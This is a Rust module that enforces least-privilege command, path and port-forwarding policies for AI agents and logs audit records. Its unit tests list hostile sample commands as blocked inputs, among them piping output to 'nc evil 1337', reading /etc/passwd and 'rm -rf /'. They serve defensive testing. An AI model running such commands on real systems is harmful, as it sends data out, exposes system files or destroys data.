//! Least-privilege policy enforcement & audit logging for AI agents.
//!
//! Enforces fail-closed command allowlists/denylists, shell-metacharacter smuggling
//! prevention, canonicalized path containment (blocking `../` and symlink escapes),
//! write/port-forward gating, expiry checks, and structured audit emission.

#![forbid(unsafe_code)]

use std::io::Write;
use std::path::{Component, Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};
use thiserror::Error;

use super::exec_rpc::ExecRequest;

/// Known shell binary basenames that require strict anti-smuggling inspection.
const SHELL_BINARIES: &[&str] = &[
    "sh",
    "bash",
    "dash",
    "zsh",
    "ksh",
    "fish",
    "ash",
    "csh",
    "tcsh",
    "mksh",
    "pwsh",
    "powershell",
    "cmd",
    "cmd.exe",
];

/// Shell metacharacter sequences disallowed during shell invocation and allowlist checks.
const SHELL_SMUGGLE_PATTERNS: &[&str] = &[";", "&&", "||", "|", "`", "$(", ">(", "<("];

/// Least-privilege capability policy bound to an AI agent session.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AgentPolicy {
    pub agent_id: String,
    /// Unix epoch timestamp (seconds) after which all requests are denied.
    pub expires_at_unix: u64,
    /// Allowed command prefixes (e.g. `["git status", "cargo test", "/usr/bin/rg"]`).
    /// Empty list denies all `exec` calls (fail-closed). `"*"` allows any non-denied command.
    #[serde(default)]
    pub allow_exec_prefixes: Vec<String>,
    /// Glob or command patterns explicitly denied (always overrides `allow_exec_prefixes`).
    #[serde(default)]
    pub deny_exec_patterns: Vec<String>,
    /// Canonical root directories the agent may access. Empty list denies all path access.
    #[serde(default)]
    pub allowed_paths: Vec<String>,
    /// Whether `write_file` / mutating file operations are permitted.
    #[serde(default)]
    pub allow_writes: bool,
    /// Whether remote/local port forwarding is permitted.
    #[serde(default)]
    pub allow_port_forward: bool,
    /// Maximum allowed command timeout in milliseconds (0 disables upper bound).
    pub max_timeout_ms: u64,
}

impl AgentPolicy {
    /// Creates a read-only policy scoped to `allowed_paths` and `allow_exec_prefixes`.
    pub fn read_only(
        agent_id: impl Into<String>,
        allowed_paths: Vec<String>,
        allow_exec_prefixes: Vec<String>,
        expires_at_unix: u64,
    ) -> Self {
        Self {
            agent_id: agent_id.into(),
            expires_at_unix,
            allow_exec_prefixes,
            deny_exec_patterns: Vec::new(),
            allowed_paths,
            allow_writes: false,
            allow_port_forward: false,
            max_timeout_ms: 30_000,
        }
    }

    /// Checks whether the policy has expired at `now_unix` seconds.
    pub fn check_not_expired_at(&self, now_unix: u64) -> Result<(), PolicyDenial> {
        if self.expires_at_unix == 0 || now_unix >= self.expires_at_unix {
            return Err(PolicyDenial::new(format!(
                "policy for agent '{}' expired at unix timestamp {}",
                self.agent_id, self.expires_at_unix
            )));
        }
        Ok(())
    }

    /// Checks whether the policy is currently valid.
    pub fn check_not_expired(&self) -> Result<(), PolicyDenial> {
        self.check_not_expired_at(now_unix_secs())
    }

    /// Validates an [`ExecRequest`] against this policy at the current wall-clock time.
    pub fn check_exec(&self, req: &ExecRequest) -> Result<(), PolicyDenial> {
        self.check_exec_at(req, now_unix_secs())
    }

    /// Validates an [`ExecRequest`] against this policy at `now_unix` seconds.
    pub fn check_exec_at(&self, req: &ExecRequest, now_unix: u64) -> Result<(), PolicyDenial> {
        self.check_not_expired_at(now_unix)?;

        if req.argv.is_empty() || req.argv[0].trim().is_empty() {
            return Err(PolicyDenial::new("empty argv is not permitted"));
        }

        if let Some(req_timeout) = req.timeout_ms
            && self.max_timeout_ms > 0
            && req_timeout > self.max_timeout_ms
        {
            return Err(PolicyDenial::new(format!(
                "requested timeout_ms ({req_timeout}) exceeds policy max_timeout_ms ({})",
                self.max_timeout_ms
            )));
        }

        if let Some(ref cwd) = req.cwd {
            self.check_path_at(cwd, false, now_unix)?;
        }

        // Reject NUL/newline injection in any argument and traversal in executable path.
        for arg in &req.argv {
            if arg.contains('\0') || arg.contains('\n') || arg.contains('\r') {
                return Err(PolicyDenial::new(
                    "command argument contains forbidden control character (NUL/CR/LF)",
                ));
            }
        }
        if Path::new(&req.argv[0])
            .components()
            .any(|c| matches!(c, Component::ParentDir))
        {
            return Err(PolicyDenial::new(format!(
                "executable path '{}' contains forbidden parent-dir traversal ('..')",
                req.argv[0]
            )));
        }

        // Check shell metacharacter smuggling.
        let is_shell = is_shell_invocation(&req.argv);
        if let Some(meta) = find_shell_metacharacter(&req.argv) {
            if is_shell {
                return Err(PolicyDenial::new(format!(
                    "shell metacharacter smuggling ('{meta}') blocked in shell invocation"
                )));
            }
            return Err(PolicyDenial::new(format!(
                "shell metacharacter smuggling ('{meta}') blocked by command allowlist policy"
            )));
        }

        let full_cmd = req.argv.join(" ");
        let argv0 = &req.argv[0];
        let argv0_base = Path::new(argv0)
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or(argv0.as_str());

        // Deny patterns always win over allow prefixes.
        for pattern in &self.deny_exec_patterns {
            if matches_deny_pattern(pattern, &full_cmd, &req.argv, argv0_base) {
                return Err(PolicyDenial::new(format!(
                    "command '{}' matched deny pattern '{pattern}'",
                    full_cmd
                )));
            }
        }

        // Fail-closed allowlist check.
        if self.allow_exec_prefixes.is_empty() {
            return Err(PolicyDenial::new(
                "no commands are allowed (allow_exec_prefixes is empty)",
            ));
        }

        let allowed = self
            .allow_exec_prefixes
            .iter()
            .any(|prefix| matches_allow_prefix(prefix, &full_cmd, &req.argv));

        if !allowed {
            return Err(PolicyDenial::new(format!(
                "command '{}' is not permitted by allow_exec_prefixes",
                full_cmd
            )));
        }

        Ok(())
    }

    /// Validates a filesystem path (read or write) at the current wall-clock time.
    ///
    /// Returns the canonicalized target path when permitted.
    pub fn check_path(&self, raw_path: &str, is_write: bool) -> Result<PathBuf, PolicyDenial> {
        self.check_path_at(raw_path, is_write, now_unix_secs())
    }

    /// Validates a filesystem path (read or write) at `now_unix` seconds.
    pub fn check_path_at(
        &self,
        raw_path: &str,
        is_write: bool,
        now_unix: u64,
    ) -> Result<PathBuf, PolicyDenial> {
        self.check_not_expired_at(now_unix)?;

        if is_write && !self.allow_writes {
            return Err(PolicyDenial::new(
                "write operations are disabled by agent policy",
            ));
        }

        if raw_path.is_empty() || raw_path.contains('\0') {
            return Err(PolicyDenial::new("path is empty or contains NUL byte"));
        }

        let path = Path::new(raw_path);
        // Explicitly reject `..` traversal components before canonicalization.
        if path
            .components()
            .any(|c| matches!(c, Component::ParentDir))
        {
            return Err(PolicyDenial::new(format!(
                "path traversal ('..') is forbidden in path '{raw_path}'"
            )));
        }

        if self.allowed_paths.is_empty() {
            return Err(PolicyDenial::new(
                "no filesystem paths are allowed (allowed_paths is empty)",
            ));
        }

        let canonical_target = canonicalize_possibly_missing(path).map_err(|e| {
            PolicyDenial::new(format!("failed to canonicalize path '{raw_path}': {e}"))
        })?;

        for allowed in &self.allowed_paths {
            if allowed.is_empty() {
                continue;
            }
            if let Ok(canonical_allowed) = canonicalize_possibly_missing(Path::new(allowed))
                && canonical_target.starts_with(&canonical_allowed)
            {
                return Ok(canonical_target);
            }
        }

        Err(PolicyDenial::new(format!(
            "path '{}' (resolved to '{}') is outside allowed_paths",
            raw_path,
            canonical_target.display()
        )))
    }

    /// Validates whether port forwarding is allowed.
    pub fn check_port_forward(&self) -> Result<(), PolicyDenial> {
        self.check_port_forward_at(now_unix_secs())
    }

    /// Validates whether port forwarding is allowed at `now_unix`.
    pub fn check_port_forward_at(&self, now_unix: u64) -> Result<(), PolicyDenial> {
        self.check_not_expired_at(now_unix)?;
        if !self.allow_port_forward {
            return Err(PolicyDenial::new(
                "port forwarding is disabled by agent policy",
            ));
        }
        Ok(())
    }
}

/// Reason a policy check rejected an agent tool call.
#[derive(Debug, Clone, PartialEq, Eq, Error)]
#[error("policy denied: {reason}")]
pub struct PolicyDenial {
    pub reason: String,
}

impl PolicyDenial {
    pub fn new(reason: impl Into<String>) -> Self {
        Self {
            reason: reason.into(),
        }
    }
}

/// Outcome recorded in an [`AgentAuditEntry`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AuditDecision {
    Allowed,
    Denied,
}

/// Structured audit record emitted for every policy-checked agent tool call.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AgentAuditEntry {
    pub timestamp_unix_ms: u64,
    pub agent_id: String,
    pub tool: String,
    pub target: String,
    pub decision: AuditDecision,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

/// Sink receiving [`AgentAuditEntry`] records.
pub trait AuditSink: Send + Sync {
    fn record(&self, entry: AgentAuditEntry);
}

/// In-memory audit sink (thread-safe; ideal for tests and live session diagnostics).
#[derive(Debug, Default)]
pub struct MemoryAuditSink {
    entries: Mutex<Vec<AgentAuditEntry>>,
}

impl MemoryAuditSink {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn entries(&self) -> Vec<AgentAuditEntry> {
        self.entries
            .lock()
            .map(|guard| guard.clone())
            .unwrap_or_default()
    }

    pub fn len(&self) -> usize {
        self.entries.lock().map(|g| g.len()).unwrap_or(0)
    }

    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }
}

impl AuditSink for MemoryAuditSink {
    fn record(&self, entry: AgentAuditEntry) {
        if let Ok(mut guard) = self.entries.lock() {
            guard.push(entry);
        }
    }
}

/// Audit sink writing single-line JSON records to `stderr` (never touches MCP `stdout`).
#[derive(Debug, Default)]
pub struct StderrJsonAuditSink;

impl AuditSink for StderrJsonAuditSink {
    fn record(&self, entry: AgentAuditEntry) {
        if let Ok(line) = serde_json::to_string(&entry) {
            let mut stderr = std::io::stderr().lock();
            let _ = writeln!(stderr, "{line}");
        }
    }
}

/// Enforces an [`AgentPolicy`] and emits an [`AgentAuditEntry`] for every allowed or denied call.
#[derive(Clone)]
pub struct PolicyEnforcer {
    policy: AgentPolicy,
    sink: Arc<dyn AuditSink>,
}

impl PolicyEnforcer {
    pub fn new(policy: AgentPolicy) -> Self {
        Self {
            policy,
            sink: Arc::new(MemoryAuditSink::new()),
        }
    }

    pub fn with_sink(policy: AgentPolicy, sink: Arc<dyn AuditSink>) -> Self {
        Self { policy, sink }
    }

    pub fn policy(&self) -> &AgentPolicy {
        &self.policy
    }

    fn emit(&self, tool: &str, target: String, result: &Result<(), PolicyDenial>) {
        let (decision, reason) = match result {
            Ok(()) => (AuditDecision::Allowed, None),
            Err(denial) => (AuditDecision::Denied, Some(denial.reason.clone())),
        };
        self.sink.record(AgentAuditEntry {
            timestamp_unix_ms: now_unix_ms(),
            agent_id: self.policy.agent_id.clone(),
            tool: tool.to_string(),
            target,
            decision,
            reason,
        });
    }

    pub fn enforce_exec(&self, req: &ExecRequest) -> Result<(), PolicyDenial> {
        let res = self.policy.check_exec(req);
        self.emit("nsh_exec", req.argv.join(" "), &res);
        res
    }

    pub fn enforce_path(
        &self,
        tool: &str,
        raw_path: &str,
        is_write: bool,
    ) -> Result<PathBuf, PolicyDenial> {
        let res = self.policy.check_path(raw_path, is_write);
        let unit_res = res.as_ref().map(|_| ()).map_err(Clone::clone);
        self.emit(tool, raw_path.to_string(), &unit_res);
        res
    }

    pub fn enforce_read_only_tool(&self, tool: &str, target: &str) -> Result<(), PolicyDenial> {
        let res = self.policy.check_not_expired();
        self.emit(tool, target.to_string(), &res);
        res
    }

    pub fn enforce_port_forward(&self, target: &str) -> Result<(), PolicyDenial> {
        let res = self.policy.check_port_forward();
        self.emit("nsh_port_forward", target.to_string(), &res);
        res
    }
}

/// Iterative glob matcher supporting `*` (zero or more chars) and `?` (single char).
/// Guaranteed O(N*M) worst-case without recursion or exponential backtracking.
pub fn glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();

    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star_pi: Option<usize> = None;
    let mut star_ti: usize = 0;

    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_pi = Some(pi);
            pi += 1;
            star_ti = ti;
        } else if let Some(sp) = star_pi {
            pi = sp + 1;
            star_ti += 1;
            ti = star_ti;
        } else {
            return false;
        }
    }

    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }

    pi == p.len()
}

fn is_shell_binary(token: &str) -> bool {
    let base = Path::new(token)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(token);
    SHELL_BINARIES
        .iter()
        .any(|s| base.eq_ignore_ascii_case(s))
}

fn is_shell_invocation(argv: &[String]) -> bool {
    if argv.is_empty() {
        return false;
    }
    if is_shell_binary(&argv[0]) {
        return true;
    }
    let base0 = Path::new(&argv[0])
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(&argv[0]);
    if base0.eq_ignore_ascii_case("env") || base0.eq_ignore_ascii_case("busybox") {
        for arg in &argv[1..] {
            if arg.starts_with('-') || arg.contains('=') {
                continue;
            }
            return is_shell_binary(arg);
        }
    }
    false
}

fn find_shell_metacharacter(argv: &[String]) -> Option<&'static str> {
    for arg in argv {
        for &meta in SHELL_SMUGGLE_PATTERNS {
            if arg.contains(meta) {
                return Some(meta);
            }
        }
    }
    None
}

fn has_glob_meta(s: &str) -> bool {
    s.contains('*') || s.contains('?')
}

fn matches_deny_pattern(pattern: &str, full_cmd: &str, argv: &[String], argv0_base: &str) -> bool {
    let pat = pattern.trim();
    if pat.is_empty() {
        return false;
    }
    if has_glob_meta(pat) {
        return glob_match(pat, full_cmd)
            || glob_match(pat, &argv[0])
            || glob_match(pat, argv0_base);
    }

    let pat_tokens: Vec<&str> = pat.split_whitespace().collect();
    if pat_tokens.len() == 1 {
        let tok = pat_tokens[0];
        if argv[0] == tok || argv0_base == tok {
            return true;
        }
        // Catch wrapped execution such as `sudo rm` or `env rm`.
        if argv.len() > 1
            && matches!(argv0_base, "sudo" | "env" | "nohup" | "nice" | "timeout")
            && argv[1..].iter().any(|a| {
                let ab = Path::new(a)
                    .file_name()
                    .and_then(|s| s.to_str())
                    .unwrap_or(a.as_str());
                a == tok || ab == tok
            })
        {
            return true;
        }
        return false;
    }

    // Multi-token deny pattern (e.g. "rm -rf"): match contiguous token subsequence.
    if argv.len() >= pat_tokens.len() {
        for window in argv.windows(pat_tokens.len()) {
            let matched = window.iter().enumerate().all(|(i, arg)| {
                if i == 0 {
                    let base = Path::new(arg)
                        .file_name()
                        .and_then(|s| s.to_str())
                        .unwrap_or(arg.as_str());
                    arg == pat_tokens[i] || base == pat_tokens[i]
                } else {
                    arg == pat_tokens[i]
                }
            });
            if matched {
                return true;
            }
        }
    }
    full_cmd == pat
}

fn matches_allow_prefix(prefix: &str, full_cmd: &str, argv: &[String]) -> bool {
    let pref = prefix.trim();
    if pref.is_empty() {
        return false;
    }
    if pref == "*" {
        return true;
    }
    if has_glob_meta(pref) {
        return glob_match(pref, full_cmd);
    }

    let pref_tokens: Vec<&str> = pref.split_whitespace().collect();
    if argv.len() < pref_tokens.len() {
        return false;
    }
    pref_tokens
        .iter()
        .zip(argv.iter())
        .all(|(p, a)| a == p)
}

/// Canonicalizes an existing path, or canonicalizes the deepest existing ancestor
/// and appends remaining normalized components (preventing symlink escapes even for
/// not-yet-created files).
fn canonicalize_possibly_missing(path: &Path) -> std::io::Result<PathBuf> {
    let abs = if path.is_absolute() {
        path.to_path_buf()
    } else {
        std::env::current_dir()?.join(path)
    };

    if abs.exists() {
        return std::fs::canonicalize(&abs);
    }

    let mut tail = Vec::new();
    let mut cur = abs.as_path();
    while !cur.exists() {
        let Some(name) = cur.file_name() else {
            break;
        };
        tail.push(name.to_os_string());
        match cur.parent() {
            Some(p) => cur = p,
            None => break,
        }
    }

    let mut base = if cur.exists() {
        std::fs::canonicalize(cur)?
    } else {
        cur.to_path_buf()
    };

    for comp in tail.into_iter().rev() {
        base.push(comp);
    }
    Ok(base)
}

fn now_unix_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn now_unix_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis().min(u64::MAX as u128) as u64)
        .unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;
    use std::sync::atomic::{AtomicU64, Ordering};

    use super::*;

    static TEST_SEQ: AtomicU64 = AtomicU64::new(1);

    fn temp_workspace(name: &str) -> PathBuf {
        let seq = TEST_SEQ.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!(
            "nsh-agent-policy-{name}-{}-{seq}",
            std::process::id()
        ));
        std::fs::create_dir_all(&dir).expect("create temp workspace");
        dir
    }

    fn exec_req(argv: &[&str]) -> ExecRequest {
        ExecRequest {
            id: "t1".into(),
            argv: argv.iter().map(|s| s.to_string()).collect(),
            cwd: None,
            env: BTreeMap::new(),
            stdin: None,
            timeout_ms: None,
            max_output_bytes: None,
        }
    }

    #[test]
    fn glob_matcher_handles_wildcards() {
        assert!(glob_match("git *", "git status"));
        assert!(glob_match("*rm -rf*", "sudo rm -rf /"));
        assert!(glob_match("a?c", "abc"));
        assert!(!glob_match("a?c", "abbc"));
        assert!(glob_match("***", "anything"));
    }

    #[test]
    fn command_allowlist_denylist_and_smuggling_defense() {
        let policy = AgentPolicy {
            agent_id: "coder-1".into(),
            expires_at_unix: 2_000_000_000,
            allow_exec_prefixes: vec!["git status".into(), "cargo test".into(), "sh".into()],
            deny_exec_patterns: vec!["rm -rf".into(), "*--force*".into()],
            allowed_paths: vec![],
            allow_writes: false,
            allow_port_forward: false,
            max_timeout_ms: 10_000,
        };

        // Allowed prefixes match on token boundaries
        assert!(policy.check_exec_at(&exec_req(&["git", "status", "-s"]), 1_700_000_000).is_ok());
        assert!(policy.check_exec_at(&exec_req(&["git", "push"]), 1_700_000_000).is_err());
        assert!(policy.check_exec_at(&exec_req(&["git", "status-evil"]), 1_700_000_000).is_err());

        // Deny pattern overrides allowlist
        assert!(
            policy
                .check_exec_at(&exec_req(&["cargo", "test", "--force"]), 1_700_000_000)
                .is_err()
        );

        // Shell metacharacter smuggling blocked across all variants
        for smuggled in [
            &["sh", "-c", "git status; id"][..],
            &["sh", "-c", "git status && cat /etc/passwd"][..],
            &["sh", "-c", "git status | nc evil 1337"][..],
            &["sh", "-c", "echo `whoami`"][..],
            &["sh", "-c", "echo $(id)"][..],
            &["git", "status", ";rm -rf /"][..],
        ] {
            let err = policy
                .check_exec_at(&exec_req(smuggled), 1_700_000_000)
                .expect_err("smuggled command must be denied");
            assert!(
                err.reason.contains("smuggling"),
                "unexpected denial reason for {smuggled:?}: {}",
                err.reason
            );
        }

        // Expiry check
        assert!(
            policy
                .check_exec_at(&exec_req(&["git", "status"]), 2_000_000_000)
                .is_err()
        );

        // Timeout upper bound
        let mut long_req = exec_req(&["git", "status"]);
        long_req.timeout_ms = Some(60_000);
        assert!(policy.check_exec_at(&long_req, 1_700_000_000).is_err());
    }

    #[test]
    fn path_containment_blocks_traversal_and_symlink_escape() {
        let root = temp_workspace("allowed");
        let outside = temp_workspace("outside");
        let secret = outside.join("secret.txt");
        std::fs::write(&secret, "top-secret").unwrap();

        #[cfg(unix)]
        {
            let link = root.join("escape_link");
            std::os::unix::fs::symlink(&secret, &link).expect("create symlink");

            let policy = AgentPolicy {
                agent_id: "reader".into(),
                expires_at_unix: u64::MAX,
                allow_exec_prefixes: vec![],
                deny_exec_patterns: vec![],
                allowed_paths: vec![root.to_string_lossy().into_owned()],
                allow_writes: false,
                allow_port_forward: false,
                max_timeout_ms: 5000,
            };

            // Inside allowed dir: allowed for read, denied for write
            let good_file = root.join("sub").join("new.txt");
            assert!(policy.check_path(&good_file.to_string_lossy(), false).is_ok());
            assert!(policy.check_path(&good_file.to_string_lossy(), true).is_err());

            // `../` traversal blocked
            let traversal = format!("{}/../outside/secret.txt", root.display());
            let err = policy.check_path(&traversal, false).unwrap_err();
            assert!(err.reason.contains("traversal"));

            // Symlink escape blocked after canonicalization
            let err2 = policy
                .check_path(&link.to_string_lossy(), false)
                .unwrap_err();
            assert!(err2.reason.contains("outside allowed_paths"));
        }

        let _ = std::fs::remove_dir_all(&root);
        let _ = std::fs::remove_dir_all(&outside);
    }

    #[test]
    fn enforcer_emits_audit_entries_for_allowed_and_denied() {
        let sink = Arc::new(MemoryAuditSink::new());
        let policy = AgentPolicy {
            agent_id: "audit-bot".into(),
            expires_at_unix: u64::MAX,
            allow_exec_prefixes: vec!["echo".into()],
            deny_exec_patterns: vec![],
            allowed_paths: vec![],
            allow_writes: false,
            allow_port_forward: false,
            max_timeout_ms: 5000,
        };
        let enforcer = PolicyEnforcer::with_sink(policy, sink.clone());

        assert!(enforcer.enforce_exec(&exec_req(&["echo", "ok"])).is_ok());
        assert!(enforcer.enforce_exec(&exec_req(&["cat", "/etc/passwd"])).is_err());
        assert!(enforcer.enforce_port_forward("127.0.0.1:8080").is_err());

        let entries = sink.entries();
        assert_eq!(entries.len(), 3);
        assert_eq!(entries[0].decision, AuditDecision::Allowed);
        assert_eq!(entries[0].tool, "nsh_exec");
        assert_eq!(entries[1].decision, AuditDecision::Denied);
        assert!(entries[1].reason.is_some());
        assert_eq!(entries[2].decision, AuditDecision::Denied);
        assert_eq!(entries[2].tool, "nsh_port_forward");
    }
}
